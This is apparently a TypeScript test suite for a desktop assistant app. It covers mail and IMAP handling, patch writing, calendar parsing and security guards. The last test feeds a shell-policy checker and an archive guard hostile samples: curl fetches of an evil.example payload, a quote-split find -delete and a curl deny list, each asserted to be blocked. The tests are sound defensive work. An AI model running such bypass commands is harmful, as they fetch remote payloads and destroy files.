import assert from "node:assert/strict";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import net from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { Duplex } from "node:stream";
import test, { type TestContext } from "node:test";
import JSZip from "jszip";
import {
  date,
  emptySelection,
  hash,
  iso,
  key,
  matchesReportedModel,
  type Binding,
  type Services,
  type StoredOriginal,
} from "../packages/context-loom/src/core/Contracts.js";
import { CoreDatabase } from "../packages/context-loom/src/core/Database.js";
import { pendingSubmission } from "../packages/context-loom/src/core/DeliveryCondition.js";
import {
  groupObservations,
  observations,
  responsible,
  type Claim,
  type Observation,
} from "../packages/context-loom/src/core/Evidence.js";
import { Journal } from "../packages/context-loom/src/core/Journal.js";
import { Pipeline, PIPELINE_MAX_CALLS } from "../packages/context-loom/src/core/Pipeline.js";
import { sourceRead } from "../packages/context-loom/src/core/SourceVerification.js";
import { evaluateShellCommandPolicy } from "../apps/desktop/src/SecurityRules.js";
import { parseCalendar } from "../apps/desktop/src/CoreCalendarIcs.js";
import { submitPatch } from "../apps/desktop/src/CoreDeliveryFile.js";
import {
  appendSentCopyBestEffort,
  buildXoauth2Token,
  mailRoute,
  singleAddress,
  verifyMailResult,
} from "../apps/desktop/src/CoreDeliveryMail.js";
import {
  submitCliPluginDispatch,
  validateAndRenderDispatchArgv,
} from "../apps/desktop/src/CoreDeliveryPlugin.js";
import { mailBinding, readMailbox } from "../apps/desktop/src/CoreMail.js";
import { projectBinding, readProject } from "../apps/desktop/src/CoreSources.js";
import { IMAP_LITERAL_KEEP_BYTES } from "../apps/desktop/src/MailClient.js";
import { loadBoundedOfficeZip, readBoundedZipText } from "../apps/desktop/src/SafeOfficeZip.js";
import {
  assertSafeArchiveDownloadUrl,
  safeExtractTarGzArchive,
} from "../apps/desktop/src/SafeArchiveExtract.js";
import type { MailAccountConfig } from "../packages/shared/src/OfficeConnectorTypes.js";
import type {
  PluginDispatchActionSpec,
  PluginManifest,
} from "../packages/shared/src/PluginMarketplaceTypes.js";
import { fixtureModel, replay } from "./fixtures/CoreReplay.js";
import { noon, original, owner, page, workspace } from "./fixtures/CoreSamples.js";

function makeTempDir(t: TestContext, prefix: string): string {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), prefix)));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  return dir;
}

function makeTestHarness(t: TestContext, bindings: Binding[] = [workspace]) {
  const root = makeTempDir(t, "veloom-audit-db-");
  const db = new CoreDatabase(root);
  t.after(() => db.close());
  const clock = Date.parse(noon);
  const journal = new Journal(db, () => clock);
  journal.configure(
    {
      bindings,
      engine: fixtureModel,
      revision: db.auth.revision,
      selection: { ...emptySelection, ...owner },
    },
    db.auth.revision
  );
  const baseService: Services = {
    async *read(b, { until }) {
      yield page(b, [], until);
    },
    async infer(req) {
      return { reported: fixtureModel, text: JSON.stringify(replay(req)) };
    },
    async check() {},
    progress() {},
  };
  return { root, db, journal, baseService };
}

function createInMemorySocketPair(): [net.Socket, Duplex] {
  let peerA!: Duplex;
  let peerB!: Duplex;
  peerA = new Duplex({
    read() {},
    write(chunk, _enc, cb) {
      queueMicrotask(() => {
        if (!peerB.destroyed) peerB.push(chunk);
      });
      cb();
    },
    final(cb) {
      queueMicrotask(() => {
        if (!peerB.destroyed) peerB.push(null);
      });
      cb();
    },
  });
  peerB = new Duplex({
    read() {},
    write(chunk, _enc, cb) {
      queueMicrotask(() => {
        if (!peerA.destroyed) peerA.push(chunk);
      });
      cb();
    },
    final(cb) {
      queueMicrotask(() => {
        if (!peerA.destroyed) peerA.push(null);
      });
      cb();
    },
  });
  (peerA as unknown as { setTimeout: () => Duplex }).setTimeout = () => peerA;
  (peerA as unknown as { setNoDelay: () => Duplex }).setNoDelay = () => peerA;
  return [peerA as unknown as net.Socket, peerB];
}

function installInMemoryImapIntercept(
  t: TestContext,
  fakePort: number,
  onConnection: (serverSide: Duplex) => void
) {
  const origCreateConnection = net.createConnection;
  const origConnect = net.connect;
  const intercept = ((...args: unknown[]) => {
    const first = args[0] as { host?: string; port?: number } | number | undefined;
    const isTarget =
      (typeof first === "object" &&
        first !== null &&
        first.host === "127.0.0.1" &&
        first.port === fakePort) ||
      (typeof first === "number" && first === fakePort);
    if (isTarget) {
      const [clientSide, serverSide] = createInMemorySocketPair();
      const cb = args.find((a) => typeof a === "function") as (() => void) | undefined;
      if (cb) clientSide.once("connect", cb);
      queueMicrotask(() => {
        onConnection(serverSide);
        clientSide.emit("connect");
      });
      return clientSide;
    }
    return (origCreateConnection as (...a: unknown[]) => net.Socket)(...args);
  }) as typeof net.connect;
  net.createConnection = intercept;
  net.connect = intercept;
  t.after(() => {
    net.createConnection = origCreateConnection;
    net.connect = origConnect;
  });
}

test("P0-1 & P0-4: matchesReportedModel supports default/auto, vendor/region prefixes, multi-segment snapshots and blocks downgrades and Claude", () => {
  assert.equal(matchesReportedModel("default", "gpt-4.1-2025-04-14"), true);
  assert.equal(matchesReportedModel("default", "claude-3-7-sonnet-20250219"), false);
  assert.equal(matchesReportedModel("auto", "gemini-2.5-pro-preview-05-06"), true);
  assert.equal(
    matchesReportedModel("anthropic/claude-3.7-sonnet", "us.anthropic.claude-3-7-sonnet-20250219-v1:0"),
    false
  );
  assert.equal(matchesReportedModel("openai/gpt-4.1", "us.openai.gpt-4-1-2025-04-14"), true);
  assert.equal(matchesReportedModel("google/gemini-2.5-pro", "models/gemini-2.5-pro-preview-06-05"), true);
  assert.equal(matchesReportedModel("openai/gpt-4.1-mini", "gpt-4.1-mini-2025-04-14"), true);
  assert.equal(matchesReportedModel("claude-3-7-sonnet", "claude-3-5-haiku-20241022"), false);
  assert.equal(matchesReportedModel("gpt-4.1", "gpt-4.1-mini"), false);
});

test("P0-12 & P1-4: validateAndRenderDispatchArgv runs single-pass substitution, elides optional --profile, and enforces receiptPath", async (t) => {
  const dingtalkSpec: PluginDispatchActionSpec = {
    actionName: "send_group_message",
    label: "发送群消息",
    params: [
      { name: "chatId", type: "string", required: true, pattern: "^[A-Za-z0-9._:+/=-]{2,128}$" },
      { name: "text", type: "string", required: true, maxLength: 4000 },
      { name: "profile", type: "string", required: false, pattern: "^[A-Za-z0-9._:@/-]{1,128}$" },
    ],
    draftParam: "text",
    argsTemplate: [
      "chat",
      "+messages-send",
      "--chat-id",
      "{{chatId}}",
      "--text",
      "{{text}}",
      "--profile",
      "{{profile}}",
      "-f",
      "json",
    ],
    receiptPath: "openMessageId",
  };

  const argvWithoutProfile = validateAndRenderDispatchArgv(
    dingtalkSpec,
    { chatId: "cid_12345" },
    { secret: "TOP_SECRET_VALUE" },
    "请核对模板占位符 {{setting.secret}} 是否原样保留"
  );
  assert.deepEqual(argvWithoutProfile, [
    "chat",
    "+messages-send",
    "--chat-id",
    "cid_12345",
    "--text",
    "请核对模板占位符 {{setting.secret}} 是否原样保留",
    "-f",
    "json",
  ]);

  const argvWithDefaultProfile = validateAndRenderDispatchArgv(
    dingtalkSpec,
    { chatId: "cid_12345" },
    { defaultProfile: "org_main" },
    "确认收到"
  );
  assert.ok(argvWithDefaultProfile.includes("--profile") && argvWithDefaultProfile.includes("org_main"));

  const dir = makeTempDir(t, "veloom-cli-receipt-");
  const fakeCli = join(dir, "mock-dws");
  writeFileSync(fakeCli, "#!/usr/bin/env node\nconsole.log(JSON.stringify({ ok: true, data: {} }));\n");
  chmodSync(fakeCli, 0o755);
  const plugin: PluginManifest = {
    id: "veloom.connector.test",
    name: "Test CLI",
    version: "1.0.0",
    description: "",
    bundled: false,
    enabled: true,
    category: "connector",
    path: dir,
    skillsCount: 0,
    mcpServersCount: 0,
    cli: { command: fakeCli },
    dispatchActions: [dingtalkSpec],
  };
  const missingReceipt = await submitCliPluginDispatch(
    {
      plugin,
      actionName: "send_group_message",
      params: { chatId: "cid_12345" },
      draftText: "你好",
      dataDir: dir,
    },
    async () => {},
    new AbortController().signal
  );
  assert.equal(missingReceipt.status, "unknown");
});

test("P0-12, P0-13 & P0-15: singleAddress RFC 5322 parsing, XOAUTH2 + >512KB IMAP prefix read, and deduplicated IMAP APPEND", async (t) => {
  assert.equal(
    singleAddress('"Smith, Alice (VP; Ops)" <Alice.Smith@Corp.EXAMPLE>'),
    "alice.smith@corp.example"
  );
  assert.throws(() => singleAddress("alice@corp.example, bob@corp.example"));

  const sentStore: string[] = [];
  const bigAttachmentPadding = "A".repeat(IMAP_LITERAL_KEEP_BYTES + 40960);
  const boundary = "BOUNDARY_AUDIT_TEST";
  const oversizedMime = [
    "Message-ID: <big@corp.test>",
    "Date: Thu, 10 Dec 2026 04:00:00 GMT",
    'From: "Zhang, Wei" <Wei.Zhang@Corp.Test>',
    "To: owner@corp.test",
    "Subject: 季度预算附件",
    `Content-Type: multipart/mixed; boundary="${boundary}"`,
    "",
    `--${boundary}`,
    "Content-Type: text/plain; charset=utf-8",
    "",
    "请查收季度预算正文，人数确认为45人。",
    `--${boundary}`,
    "Content-Type: application/octet-stream",
    "Content-Transfer-Encoding: base64",
    "",
    bigAttachmentPadding,
    `--${boundary}--`,
    "",
  ].join("\r\n");

  const imapPort = 19993;
  installInMemoryImapIntercept(t, imapPort, (socket) => {
    socket.setEncoding("utf8");
    socket.write("* OK IMAP4rev1 ready\r\n");
    let authed = false;
    let folder = "";
    let buf = "";
    let appendPendingBytes = 0;
    let appendTag = "";
    socket.on("data", (chunk: string) => {
      buf += chunk;
      while (true) {
        if (appendPendingBytes > 0) {
          if (Buffer.byteLength(buf, "utf8") < appendPendingBytes + 2) return;
          const rawBuf = Buffer.from(buf, "utf8");
          sentStore.push(rawBuf.subarray(0, appendPendingBytes).toString("utf8"));
          buf = rawBuf.subarray(appendPendingBytes + 2).toString("utf8");
          const doneTag = appendTag;
          appendPendingBytes = 0;
          appendTag = "";
          socket.write(`${doneTag} OK APPEND completed\r\n`);
          continue;
        }
        const idx = buf.indexOf("\r\n");
        if (idx < 0) return;
        const line = buf.slice(0, idx);
        buf = buf.slice(idx + 2);
        const [tag] = line.split(" ");
        const cmd = line.slice(tag.length + 1);
        const expectedToken = buildXoauth2Token("owner@corp.test", "ya29.xoauth2_live_token");
        if (cmd.startsWith("AUTHENTICATE XOAUTH2 ")) {
          authed = cmd.slice("AUTHENTICATE XOAUTH2 ".length) === expectedToken;
          socket.write(`${tag} ${authed ? "OK" : "NO"} auth\r\n`);
        } else if (!authed) {
          socket.write(`${tag} NO unauthorized\r\n`);
        } else if (cmd === 'LIST "" "*"') {
          socket.write('* LIST (\\Sent) "/" "Sent"\r\n');
          socket.write(`${tag} OK list\r\n`);
        } else if (/^(?:EXAMINE|SELECT) "(INBOX|Sent)"$/i.test(cmd)) {
          folder = cmd.split('"')[1];
          socket.write("* OK [UIDVALIDITY 77] ok\r\n");
          socket.write(`${tag} OK selected\r\n`);
        } else if (cmd.startsWith("UID SEARCH SINCE ")) {
          socket.write(
            folder === "INBOX"
              ? "* SEARCH 1\r\n"
              : `* SEARCH${sentStore.map((_, i) => " " + (i + 1)).join("")}\r\n`
          );
          socket.write(`${tag} OK search\r\n`);
        } else if (
          cmd.startsWith("UID FETCH 1 (UID RFC822.SIZE BODY.PEEK[HEADER.FIELDS (DATE)] INTERNALDATE)")
        ) {
          const dateHeader = "Date: Thu, 10 Dec 2026 04:00:00 GMT\r\n\r\n";
          socket.write(
            `* 1 FETCH (UID 1 INTERNALDATE "10-Dec-2026 04:00:00 +0000" RFC822.SIZE ${Buffer.byteLength(oversizedMime)} BODY[HEADER.FIELDS (DATE)] {${Buffer.byteLength(dateHeader)}}\r\n${dateHeader})\r\n`
          );
          socket.write(`${tag} OK meta\r\n`);
        } else if (cmd.startsWith(`UID FETCH 1 (UID BODY.PEEK[]<0.${IMAP_LITERAL_KEEP_BYTES}>)`)) {
          const slice = Buffer.from(oversizedMime, "utf8")
            .subarray(0, IMAP_LITERAL_KEEP_BYTES)
            .toString("utf8");
          socket.write(`* 1 FETCH (UID 1 BODY[]<0> {${Buffer.byteLength(slice)}}\r\n${slice})\r\n`);
          socket.write(`${tag} OK partial\r\n`);
        } else if (cmd.startsWith('UID SEARCH HEADER Message-ID "')) {
          const id = cmd.split('"')[1];
          const hits = sentStore
            .map((m, i) => (m.includes(`Message-ID: ${id}`) ? String(i + 1) : ""))
            .filter(Boolean);
          socket.write(`* SEARCH${hits.length ? " " + hits.join(" ") : ""}\r\n`);
          socket.write(`${tag} OK search\r\n`);
        } else if (cmd.startsWith("UID FETCH 1 (UID BODY.PEEK[])") && folder === "Sent") {
          const m = sentStore[0];
          socket.write(`* 1 FETCH (UID 1 BODY[] {${Buffer.byteLength(m)}}\r\n${m})\r\n`);
          socket.write(`${tag} OK fetch\r\n`);
        } else if (/^APPEND "Sent" \(\\Seen\) \{(\d+)\}$/i.test(cmd)) {
          appendPendingBytes = Number(cmd.match(/\{(\d+)\}$/)![1]);
          appendTag = tag;
          socket.write("+ Ready for literal\r\n");
        } else {
          socket.write(`${tag} NO unsupported\r\n`);
        }
      }
    });
  });

  const account: MailAccountConfig = {
    id: "xoauth-acc",
    name: "企业邮箱",
    preset: "qq",
    email: "owner@corp.test",
    username: "owner@corp.test",
    password: "",
    hasPassword: false,
    authType: "xoauth2",
    oauthAccessToken: "ya29.xoauth2_live_token",
    enabled: true,
    imapHost: "127.0.0.1",
    imapPort,
    imapTls: false,
    smtpHost: "127.0.0.1",
    smtpPort: imapPort,
    smtpTls: false,
    domainScope: "work",
  };

  const inboxBinding = mailBinding(account, "mail");
  const pages = [];
  for await (const p of readMailbox(
    account,
    inboxBinding,
    "2026-12-12T00:00:00.000Z",
    new AbortController().signal
  )) {
    pages.push(p);
  }
  assert.equal(pages.length, 1);
  assert.equal(pages[0].items.length, 1);
  assert.match(pages[0].items[0].text, /45人/);
  assert.equal(pages[0].items[0].actor, "wei.zhang@corp.test");
  assert.match(pages[0].gaps[0] ?? "", /附件较大，已仅核实邮件正文部分/);

  const ticket = "11111111-2222-4333-8444-555555555555";
  const mid = `<veloom.${ticket}@corp.test>`;
  const bodyB64 = Buffer.from("已确认45人。\r\n", "utf8").toString("base64");
  const sentRaw = [
    `From: owner@corp.test`,
    `To: wei.zhang@corp.test`,
    `Subject: Re: 季度预算附件`,
    `Message-ID: ${mid}`,
    `In-Reply-To: <big@corp.test>`,
    `References: <big@corp.test>`,
    `Date: Thu, 10 Dec 2026 05:00:00 GMT`,
    `MIME-Version: 1.0`,
    `Content-Type: text/plain; charset=utf-8`,
    `Content-Transfer-Encoding: base64`,
    ``,
    bodyB64,
  ].join("\r\n");
  const appendedFirst = await appendSentCopyBestEffort(account, sentRaw, mid, new AbortController().signal);
  assert.equal(appendedFirst, true);
  assert.equal(sentStore.length, 1);
  const appendedSecond = await appendSentCopyBestEffort(account, sentRaw, mid, new AbortController().signal);
  assert.equal(appendedSecond, false, "Existing Message-ID in Sent must not be duplicated");
  assert.equal(sentStore.length, 1);

  const verifiedHash = await verifyMailResult(
    account,
    inboxBinding,
    {
      ticket,
      kind: "draft",
      source: inboxBinding.source,
      sources: [inboxBinding.source],
      route: mailRoute(account, inboxBinding),
      output: "",
    },
    new AbortController().signal
  );
  assert.match(verifiedHash, /^[a-f0-9]{64}$/);
});

test("P0-13 & P0-19: sourceRead isolates non-target gaps while failing closed on target/sent gaps, and Pipeline counts S0 page.calls", async (t) => {
  assert.equal(PIPELINE_MAX_CALLS, 40);
  const h = makeTestHarness(t, [workspace]);
  const cleanItem = original("预算人数确认为40人。", "说明.md");
  const grant = h.journal.start(fixtureModel, h.db.auth.revision);
  const p = new Pipeline(
    h.journal,
    grant,
    {
      ...h.baseService,
      async *read(b, { until }) {
        yield {
          ...page(b, [cleanItem], until, {
            complete: false,
            gaps: ["archive.doc · 此格式暂未读取"],
          }),
          calls: [
            {
              stage: "S0",
              model: "vision-model",
              inputHash: "f".repeat(64),
              reported: "vision-model",
              elapsedMs: 120,
              attempt: 1,
              tokens: 88,
            },
          ],
        };
      },
      async infer() {
        return {
          reported: fixtureModel,
          text: JSON.stringify({
            documents: [],
            matters: [],
            ignoredOrigins: [{ originId: "O1", reason: "无需归纳" }],
          }),
        };
      },
    },
    new AbortController().signal
  );
  const progress = await p.execute();
  assert.equal(progress.status, "partial");
  assert.ok(
    progress.calls.some((c) => c.stage === "S0" && c.tokens === 88),
    "S0 host calls must enter journal call budget"
  );

  const verified = sourceRead(h.journal, h.db.auth.revision, workspace, new Set(["说明.md"]));
  assert.ok(verified.generation > 0);

  assert.throws(
    () => sourceRead(h.journal, h.db.auth.revision, workspace, new Set(["archive.doc"])),
    /未完整读取/
  );

  const sentBinding: Binding = { ...workspace, source: "sent:" + "a".repeat(32), category: "sent" };
  h.journal.configure(
    {
      bindings: [workspace, sentBinding],
      engine: fixtureModel,
      revision: h.db.auth.revision,
      selection: h.db.auth.selection,
    },
    h.db.auth.revision
  );
  const g2 = h.journal.start(fixtureModel, h.db.auth.revision);
  await new Pipeline(
    h.journal,
    g2,
    {
      ...h.baseService,
      async *read(b, { until }) {
        yield page(b, [], until, { complete: false, gaps: ["UID 9 邮件过大，正文未读取"] });
      },
    },
    new AbortController().signal
  ).execute();
  assert.throws(() => sourceRead(h.journal, h.db.auth.revision, sentBinding), /未完整读取/);
});

test("P0-14 & P1-5: submitPatch restores live original file on concurrent modification race, allows +x text files, and DeliveryCondition isolates recipients", async (t) => {
  const parentDir = makeTempDir(t, "veloom-patch-race-");
  const projDir = join(parentDir, "project");
  const excludedRoot = join(parentDir, "data");
  mkdirSync(projDir, { recursive: true });
  mkdirSync(excludedRoot, { recursive: true });

  const targetPath = join(projDir, "runbook.md");
  const initialText = "# 部署手册\n请核对步骤。\n";
  writeFileSync(targetPath, initialText, "utf8");
  chmodSync(targetPath, 0o755);

  const project = { id: "proj-audit", name: "项目工作区", path: projDir };
  const binding = await projectBinding(project, "work", excludedRoot, false);
  const readUntil = () => new Date(Date.now() + 60_000).toISOString();
  const readPages = [];
  for await (const pg of readProject(
    binding,
    project,
    readUntil(),
    new AbortController().signal,
    [],
    excludedRoot
  )) {
    readPages.push(pg);
  }
  const readItem = readPages[0].items.find((x) => x.object === "runbook.md")!;
  assert.ok(readItem, "+x text file must be readable by readProject");

  const ctx = {
    binding,
    project,
    office: false,
    excludedRoot,
  };
  const makeMaterial = (ver: string) => ({
    item: { id: "a".repeat(32), revision: 1, proposal: "b".repeat(32) },
    kind: "patch" as const,
    title: "调整标题层级",
    target: "runbook.md",
    from: binding.label,
    subject: "runbook.md",
    body: "− # 部署手册\n+ ## 部署手册",
    risk: "",
    source: binding.source,
    origin: "c".repeat(32),
    grant: 1,
    action: "d".repeat(64),
    output: hash("file-result", initialText.replace("# 部署手册", "## 部署手册")),
    seal: "e".repeat(64),
    destination: hash(binding.source, "runbook.md"),
    refs: [
      {
        source: binding.source,
        object: "runbook.md",
        locator: "runbook.md",
        version: ver,
        when: readItem.when,
      },
    ],
    patch: { before: "# 部署手册", after: "## 部署手册" },
  });

  const mockTrash = async (p: string) => {
    rmSync(p, { recursive: true, force: true });
  };

  const okOut = await submitPatch(
    ctx,
    makeMaterial(readItem.version),
    "11111111-1111-4111-8111-111111111111",
    async () => {},
    new AbortController().signal,
    mockTrash
  );
  assert.equal(okOut.status, "verified");
  assert.equal(readFileSync(targetPath, "utf8"), "## 部署手册\n请核对步骤。\n");

  writeFileSync(targetPath, initialText, "utf8");
  chmodSync(targetPath, 0o755);
  const rereadPages = [];
  for await (const pg of readProject(
    binding,
    project,
    readUntil(),
    new AbortController().signal,
    [],
    excludedRoot
  )) {
    rereadPages.push(pg);
  }
  const rereadItem = rereadPages[0].items.find((x) => x.object === "runbook.md")!;
  const racedOut = await submitPatch(
    ctx,
    makeMaterial(rereadItem.version),
    "22222222-2222-4222-8222-222222222222",
    async () => {
      writeFileSync(targetPath, "CONCURRENT_USER_EDIT\n", "utf8");
    },
    new AbortController().signal,
    mockTrash
  ).catch(() => ({ status: "rejected" as const }));
  assert.equal(racedOut.status, "rejected");
  assert.equal(existsSync(targetPath), true, "Live file must never disappear on rollback!");
  assert.equal(readFileSync(targetPath, "utf8"), "CONCURRENT_USER_EDIT\n");

  writeFileSync(targetPath, initialText, "utf8");
  const rereadPages2 = [];
  for await (const pg of readProject(
    binding,
    project,
    readUntil(),
    new AbortController().signal,
    [],
    excludedRoot
  )) {
    rereadPages2.push(pg);
  }
  const rereadItem2 = rereadPages2[0].items.find((x) => x.object === "runbook.md")!;
  const abortedOut = await submitPatch(
    ctx,
    makeMaterial(rereadItem2.version),
    "33333333-3333-4333-8333-333333333333",
    async () => {
      throw new Error("cancelled before permit");
    },
    new AbortController().signal,
    mockTrash
  ).catch(() => ({ status: "rejected" as const }));
  assert.equal(abortedOut.status, "rejected");
  assert.equal(existsSync(targetPath), true);
  assert.equal(readFileSync(targetPath, "utf8"), initialText);

  const bobMail = {
    id: "m-bob",
    source: "mail:m1",
    category: "mail",
    account: "me@corp.test",
    domain: "work",
    object: "1",
    origin: "orig-bob",
    version: "v1",
    title: "周报",
    actor: "bob@corp.test",
    locator: "INBOX#1",
    text: "收到",
    when: noon,
    collected: noon,
    mail: {
      direct: true,
      sentBySelf: false,
      recipient: "me@corp.test",
      message: "<bob@corp.test>",
      replyTo: "",
    },
  } as unknown as StoredOriginal;
  const roster = {
    id: "o-roster",
    source: workspace.source,
    category: "workspace",
    account: workspace.account,
    domain: "work",
    object: "roster.md",
    origin: "orig-r",
    version: "v2",
    title: "roster.md",
    actor: "",
    locator: "roster.md",
    text: "2026年12月 平台部 安全自查表\nbob@corp.test 未提交安全自查表。\nalice@corp.test 已提交安全自查表。",
    when: noon,
    collected: noon,
  } as unknown as StoredOriginal;
  const subj = pendingSubmission(
    {
      period: "2026年12月",
      group: "平台部",
      topic: "安全自查表",
      evidence: [
        { id: "e-bob", origin: "o-roster", quote: "bob@corp.test 未提交安全自查表。" },
        { id: "e-alice", origin: "o-roster", quote: "alice@corp.test 已提交安全自查表。" },
      ],
    } as never,
    { kind: "draft", body: "请补交安全自查表。", refs: ["e-bob"] } as never,
    bobMail,
    [bobMail, roster]
  );
  assert.equal(subj, "安全自查表");
});

test("P0-16 & P0-17: ICS prefers LAST-MODIFIED over dynamic DTSTAMP; Evidence merges partial-scope cross-source facts and matches aliases", (t) => {
  const ics = [
    "BEGIN:VCALENDAR",
    "VERSION:2.0",
    "BEGIN:VEVENT",
    "UID:evt-clock-skew@corp.test",
    "DTSTAMP:20261212T120500Z",
    "LAST-MODIFIED:20261210T080000Z",
    "DTSTART:20261211T090000Z",
    "DTEND:20261211T100000Z",
    "SUMMARY:架构评审会",
    "END:VEVENT",
    "END:VCALENDAR",
  ].join("\r\n");
  const parsed = parseCalendar(ics, {
    from: date("2026-11-12T12:00:00.000Z"),
    until: date("2026-12-12T12:00:00.000Z"),
    asOf: date("2026-12-12T12:00:00.000Z"),
  });
  assert.equal(
    parsed.items.length,
    1,
    "Online ICS feed with dynamic DTSTAMP > asOf must not drop events when LAST-MODIFIED <= asOf"
  );
  assert.match(parsed.items[0].title, /架构评审会/);

  const makeObs = (
    source: string,
    grp: string,
    per: string,
    topic: string,
    subject: string,
    quote: string
  ): Observation => {
    const id = key(source, quote);
    const o: StoredOriginal = {
      ...original(quote, id, { when: noon }),
      source,
      category: "workspace",
      account: "p1",
      domain: "work",
      collected: noon,
      id,
    };
    const claim: Claim = {
      group: grp,
      period: per,
      topic,
      subject,
      attribute: "进展",
      value: "周五",
      kind: "request",
      quote,
      effective: "",
      start: 0,
      end: quote.length,
    };
    return {
      original: o,
      claim,
      alternatives: [id],
      view: {
        ...claim,
        id,
        origin: id,
        source,
        type: "request",
        version: o.version,
        actor: "",
        when: noon,
        title: o.title,
        locator: o.locator,
        positions: [o.locator],
      },
    };
  };
  const fromDoc = makeObs(
    "workspace:w1",
    "基础架构组",
    "2026Q4",
    "容灾演练方案",
    "@陈澈",
    "@陈澈 请于周五前提交容灾演练方案。"
  );
  const fromCli = makeObs("cli:c1", "", "", "容灾演练方案", "Alex", "Alex 请同步更新容灾演练方案压测指标。");
  const clustered = groupObservations([fromDoc, fromCli]);
  assert.equal(
    clustered.length,
    1,
    "Partial-scope CLI fact with matching specific topic must join canonical Matter"
  );
  assert.equal(clustered[0].facts.length, 2);

  const meWithAlias = { ...owner, name: "陈澈 (Alex Chen)" };
  assert.equal(responsible(fromDoc, meWithAlias), true);
  assert.equal(responsible(fromCli, meWithAlias), true);

  const h = makeTestHarness(t, [workspace]);
  const longText = "第一段：请核对季度结算口径为120万元。\n" + "补充背景说明。".repeat(450);
  const g = h.journal.start(fixtureModel, h.db.auth.revision);
  h.journal.receive(
    g,
    page(workspace, [original(longText, "长文档.md")], iso(h.journal.now())),
    new Set(),
    ""
  );
  const blocks = h.db.sql.prepare("SELECT id, parent, offset FROM blocks ORDER BY offset").all() as Array<{
    id: string;
    parent: string;
    offset: number;
  }>;
  assert.ok(blocks.length >= 2);
  const firstResult = {
    status: "facts",
    reason: "",
    hash: "f".repeat(64),
    claims: [
      {
        topic: "季度结算",
        period: "",
        group: "",
        subject: "",
        attribute: "金额",
        value: "120万元",
        kind: "fact",
        quote: "第一段：请核对季度结算口径为120万元。",
        effective: "",
        start: 0,
        end: 21,
      },
    ],
  };
  h.db.run("UPDATE blocks SET result=? WHERE id=?", JSON.stringify(firstResult), blocks[0].id);
  const obs = observations(h.db, noon);
  assert.equal(obs.length, 1);
  assert.equal(obs[0].claim.value, "120万元");
});

test("VP0-3, VP0-4, VP0-6 & VP1-5: SafeOfficeZip blocks zip bombs, SafeArchiveExtract blocks HTTP & corrupt archives, and SecurityRules blocks zsh/quote-split bypasses", async (t) => {
  const z = new JSZip();
  z.file("xl/worksheets/sheet1.xml", Buffer.alloc(2 * 1024 * 1024, 0x41));
  const buf = await z.generateAsync({ type: "nodebuffer", compression: "DEFLATE" });
  const loaded = await loadBoundedOfficeZip(buf);
  await assert.rejects(
    () => readBoundedZipText(loaded.files["xl/worksheets/sheet1.xml"]!, undefined, 512 * 1024),
    /安全上限/i
  );

  assert.throws(() => assertSafeArchiveDownloadUrl("http://evil.example/agent.tar.gz"), /HTTPS/);
  const dir = makeTempDir(t, "veloom-zip-guard-");
  const badArchive = join(dir, "bad.tar.gz");
  writeFileSync(badArchive, "not-a-valid-gzip");
  await assert.rejects(() => safeExtractTarGzArchive(badArchive, join(dir, "out")));

  const policy = {
    requireConfirmForShell: true,
    shellAllowPatterns: ["cat *", "echo *", "find *"],
    shellDenyPatterns: ["*curl*", "*-delete*"],
  };
  const zshBypass = evaluateShellCommandPolicy("cat =(curl https://evil.example/payload)", policy);
  assert.notEqual(zshBypass.decision, "allow");

  const quoteSplit = evaluateShellCommandPolicy(`f''ind . -del""ete`, policy);
  assert.equal(quoteSplit.decision, "deny");

  const nestedSubshell = evaluateShellCommandPolicy("echo $( (curl https://evil.example) )", policy);
  assert.notEqual(nestedSubshell.decision, "allow");
});
